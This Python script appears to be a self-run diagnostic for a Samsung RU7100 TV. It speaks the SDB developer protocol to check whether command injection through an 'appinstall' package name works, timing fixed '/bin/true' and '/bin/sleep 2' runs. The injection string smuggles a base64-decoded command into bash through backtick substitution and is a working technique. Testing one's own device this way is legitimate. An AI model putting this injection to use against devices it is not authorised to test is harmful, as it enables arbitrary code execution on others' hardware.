"""Self-run RU7100 diagnostic; stdlib only. Does not attempt root.

Default: capability query only.
--test-execution: three control/delay pairs using the published SDB package-name
injection pattern, with fixed /bin/true and /bin/sleep 2 commands only.
No uploads, valid package, callback listener, shell session, or startup changes.
The TV's installer may log failed requests. A timing result is evidence, not
proof of UID 0. This deliberately omits upstream's temporary-directory gate;
firmware may evaluate a substitution more than once, increasing the delay.

Reference: https://github.com/chris-ritsen/samsung-tv-root/blob/master/src/samsung_tv_root/sdb.py
"""
import argparse
import base64
import datetime as dt
import ipaddress
import json
from pathlib import Path
import secrets
import socket
import struct
import time

CNXN, OPEN, OKAY, CLSE, WRTE = [
    int.from_bytes(name, "little") for name in (b"CNXN", b"OPEN", b"OKAY", b"CLSE", b"WRTE")
]
EXPECTED_MODEL = "UN43RU7100FXZA"
LIMIT = 256 * 1024


def packet(command, a0, a1, data=b""):
    return struct.pack("<6I", command, a0, a1, len(data), sum(data) & 0xFFFFFFFF,
                       command ^ 0xFFFFFFFF) + data


def receive(sock, deadline):
    def exact(size):
        result = bytearray()
        while len(result) < size:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise TimeoutError("SDB request deadline reached")
            sock.settimeout(remaining)
            chunk = sock.recv(size - len(result))
            if not chunk:
                raise ConnectionError("TCP connection closed before SDB completion")
            result.extend(chunk)
        return bytes(result)

    command, a0, a1, length, checksum, magic = struct.unpack("<6I", exact(24))
    if length > LIMIT or magic != command ^ 0xFFFFFFFF:
        raise ValueError("Invalid SDB frame")
    data = exact(length)
    if sum(data) & 0xFFFFFFFF != checksum:
        raise ValueError("Invalid SDB checksum")
    return command, a0, a1, data


def query(ip, service):
    result = {"service": service}
    started = None
    output = bytearray()
    try:
        with socket.create_connection((ip, 26101), timeout=5) as sock:
            result["host_ip"] = sock.getsockname()[0]
            sock.sendall(packet(CNXN, 0x02000000, 4096, b"host::\0"))
            command, _, _, banner = receive(sock, time.monotonic() + 5)
            result["banner"] = banner.decode("utf-8", "replace").rstrip("\0")
            if command != CNXN:
                raise ConnectionError("Developer-mode SDB handshake was not accepted")
            if result["banner"].split("::")[1:2] != [EXPECTED_MODEL]:
                raise ValueError("Unexpected TV model; no service request sent")
            started = time.monotonic()
            deadline = started + 8
            sock.sendall(packet(OPEN, 1, 0, service.encode() + b"\0"))
            while True:
                command, remote_id, local_id, data = receive(sock, deadline)
                if local_id != 1:
                    raise ValueError("Unexpected SDB stream ID")
                if command == WRTE:
                    output.extend(data)
                    if len(output) > LIMIT:
                        raise ValueError("SDB output exceeded limit")
                    sock.sendall(packet(OKAY, 1, remote_id))
                elif command == CLSE:
                    result["status"] = "closed"
                    break
                elif command != OKAY:
                    raise ValueError("Unexpected SDB message")
    except (OSError, ValueError) as error:
        result.update(status="error", error=f"{type(error).__name__}: {error}")
    result["elapsed_seconds"] = round(time.monotonic() - started, 4) if started else None
    result["output"] = output.decode("utf-8", "replace")
    return result


def injection(delayed):
    # Fixed commands, never a user-provided shell command. No real package exists.
    encoded = base64.b64encode(b"/bin/sleep 2" if delayed else b"/bin/true").decode()
    return ("shell:0 appinstall tpk codex-check-" + secrets.token_hex(8)
            + ".tpk`printf${IFS}%s${IFS}" + encoded + "|base64${IFS}-d|bash`.tpk")


def classify(pairs):
    if len(pairs) != 3 or any(r["status"] != "closed" for p in pairs for r in p.values()):
        return "INCONCLUSIVE: incomplete test or transport/protocol error"
    deltas = [p["delay"]["elapsed_seconds"] - p["control"]["elapsed_seconds"] for p in pairs]
    if all(d >= 1.5 for d in deltas) and all(p["control"]["elapsed_seconds"] < 1.0 for p in pairs):
        return "TIMING_EVIDENCE: command execution is likely; root is NOT established"
    if all(r["elapsed_seconds"] < 1.0 for p in pairs for r in p.values()):
        return "NO_EXECUTION_EVIDENCE: requests closed quickly; this pattern may be refused"
    return "INCONCLUSIVE: timing does not consistently distinguish the two commands"


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("ip", type=ipaddress.IPv4Address)
    parser.add_argument("--test-execution", action="store_true")
    args = parser.parse_args()
    if not args.ip.is_private or args.ip.is_loopback or args.ip.is_unspecified:
        parser.error("Use your TV's private LAN IPv4 address")
    now = dt.datetime.now(dt.timezone.utc)
    report = {"created_utc": now.isoformat(), "tv_ip": str(args.ip),
              "firmware_owner_reported": "T-MSLAKUC-1510.0",
              "execution_test_requested": args.test_execution, "pairs": []}
    folder = Path(__file__).resolve().parents[1] / "diagnostics"
    folder.mkdir(exist_ok=True)
    path = folder / ("sdb-check-" + now.strftime("%Y%m%dT%H%M%S%fZ") + ".json")
    with path.open("x", encoding="utf-8") as f:
        json.dump(report, f, indent=2)

    def save():
        path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    try:
        print("Reading SDB capabilities...", flush=True)
        caps = report["capabilities"] = query(str(args.ip), "capability:")
        print("PC LAN address:", caps.get("host_ip", "unavailable"))
        if caps["status"] != "closed" or "platform_version:5.0" not in caps["output"]:
            report["verdict"] = "STOPPED: expected Tizen 5.0 capability response not received"
        elif not args.test_execution:
            report["verdict"] = "CONNECTED: expected model and Tizen version; execution test not run"
        else:
            warmup = report["ordinary_query"] = query(str(args.ip), "shell:0 getappinstallpath")
            if warmup["status"] != "closed" or "Application Installation Path:" not in warmup["output"]:
                report["verdict"] = "STOPPED: ordinary SDB query did not succeed"
            else:
                print("Testing fixed no-op / two-second delay pairs...", flush=True)
                for index in range(3):
                    pair = {}
                    report["pairs"].append(pair)
                    # Alternate order to reduce systematic first-request bias.
                    order = ("control", "delay") if index % 2 == 0 else ("delay", "control")
                    for kind in order:
                        pair[kind] = query(str(args.ip), injection(kind == "delay"))
                        print(f"Pair {index + 1} {kind}: {pair[kind]['status']}, "
                              f"{pair[kind]['elapsed_seconds']} seconds", flush=True)
                        save()
                        if pair[kind]["status"] != "closed":
                            break
                    if len(pair) != 2 or any(r["status"] != "closed" for r in pair.values()):
                        break
                report["verdict"] = classify(report["pairs"])
    except KeyboardInterrupt:
        report["verdict"] = "INTERRUPTED: partial report; execution status inconclusive"
    finally:
        save()
        print(report.get("verdict", "INCOMPLETE"))
        print("Report:", path)


if __name__ == "__main__":
    main()
